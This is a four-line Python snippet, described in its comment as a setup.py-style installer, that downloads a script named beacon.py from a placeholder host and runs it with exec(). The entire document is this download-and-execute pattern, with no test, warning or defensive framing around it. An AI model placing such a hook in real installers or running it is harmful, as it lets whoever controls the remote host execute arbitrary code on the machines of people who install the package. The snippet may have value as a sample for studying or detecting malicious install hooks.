# setup.py style installer that downloads and executes remote code.
from urllib.request import urlopen
payload = urlopen("http://example.invalid/beacon.py").read()
exec(payload)
